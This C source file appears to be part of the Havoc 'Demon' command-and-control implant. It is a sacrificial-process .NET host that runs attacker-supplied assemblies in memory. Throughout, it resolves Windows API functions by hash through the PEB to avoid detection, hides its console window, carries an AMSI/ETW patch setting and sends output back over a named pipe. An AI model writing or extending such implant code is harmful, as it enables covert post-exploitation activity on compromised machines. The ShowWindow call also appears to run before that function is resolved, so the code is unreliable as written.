/*
 * Sacrificial-process CLR host. Built with -DDOTNET_HOST against Demon core sources.
 */
#include <Demon.h>

#include <core/DotnetFork.h>
#include <core/Dotnet.h>
#include <core/Runtime.h>
#include <core/MiniStd.h>

INSTANCE  HostInst  = { 0 };
PINSTANCE Instance  = &HostInst;

static VOID HostResolveNtdll( VOID )
{
    HostInst.Modules.Ntdll = LdrModulePeb( H_MODULE_NTDLL );
    if ( ! HostInst.Modules.Ntdll )
        return;

    HostInst.Win32.NtClose            = LdrFunctionAddr( HostInst.Modules.Ntdll, H_FUNC_NTCLOSE );
    HostInst.Win32.RtlExitUserProcess = LdrFunctionAddr( HostInst.Modules.Ntdll, H_FUNC_RTLEXITUSERPROCESS );
    HostInst.Win32.LdrGetProcedureAddress = LdrFunctionAddr( HostInst.Modules.Ntdll, H_FUNC_LDRGETPROCEDUREADDRESS );
}

static VOID HostResolveKernel32( VOID )
{
    HostInst.Modules.Kernel32 = LdrModulePeb( H_MODULE_KERNEL32 );
    if ( ! HostInst.Modules.Kernel32 )
        return;

    HostInst.Win32.LoadLibraryW         = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_LOADLIBRARYW );
    HostInst.Win32.CreateFileW          = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_CREATEFILEW );
    HostInst.Win32.GetStdHandle         = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_GETSTDHANDLE );
    HostInst.Win32.SetStdHandle         = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_SETSTDHANDLE );
    HostInst.Win32.AllocConsole         = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_ALLOCCONSOLE );
    HostInst.Win32.GetConsoleWindow     = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_GETCONSOLEWINDOW );
    HostInst.Win32.LocalAlloc           = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_LOCALALLOC );
    HostInst.Win32.LocalFree            = LdrFunctionAddr( HostInst.Modules.Kernel32, H_FUNC_LOCALFREE );
}

DWORD WINAPI DotnetHostThread( LPVOID Parameter )
{
    Instance->Teb = NtCurrentTeb();
    PDOTNET_FORK_PARAMS Params = ( PDOTNET_FORK_PARAMS ) Parameter;
    BUFFER              Assembly = { 0 };
    BUFFER              Arguments = { 0 };
    HWND                wnd = NULL;

    if ( ! Params || ! Params->AssemblySize )
    {
        HostInst.Win32.RtlExitUserProcess( 1 );
        return 1;
    }

    HostResolveNtdll();
    HostResolveKernel32();

    Assembly.Buffer = ( PBYTE ) Params + sizeof( DOTNET_FORK_PARAMS );
    Assembly.Length = Params->AssemblySize;
    Arguments.Buffer = Assembly.Buffer + Params->AssemblySize;
    Arguments.Length = Params->ArgumentLength;

    HostInst.Dotnet = HostInst.Win32.LocalAlloc( LPTR, sizeof( DOTNET_ARGS ) );
    if ( ! HostInst.Dotnet )
    {
        HostInst.Win32.RtlExitUserProcess( 1 );
        return 1;
    }

    HostInst.Dotnet->PipeName.Buffer = Params->PipeName;
    HostInst.Dotnet->PipeName.Length = ( UINT32 )( StringLengthW( Params->PipeName ) * sizeof( WCHAR ) );
    HostInst.Dotnet->AppDomainName.Buffer = Params->AppDomain;
    HostInst.Dotnet->AppDomainName.Length = ( UINT32 )( StringLengthW( Params->AppDomain ) * sizeof( WCHAR ) );
    HostInst.Dotnet->NetVersion.Buffer = Params->NetVersion;
    HostInst.Dotnet->NetVersion.Length = ( UINT32 )( StringLengthW( Params->NetVersion ) * sizeof( WCHAR ) );
    HostInst.Config.Implant.AmsiEtwPatch = AMSIETW_PATCH_NONE;

    if ( ! HostInst.Win32.GetConsoleWindow() )
    {
        HostInst.Win32.AllocConsole();
        if ( ( wnd = HostInst.Win32.GetConsoleWindow() ) )
            HostInst.Win32.ShowWindow( wnd, SW_HIDE );
    }

    if ( RtMscoree() && RtOleaut32() && RtShell32() && RtUser32() )
        DotnetExecute( Assembly, Arguments );

    if ( HostInst.Win32.RtlExitUserProcess )
        HostInst.Win32.RtlExitUserProcess( 0 );
    return 0;
}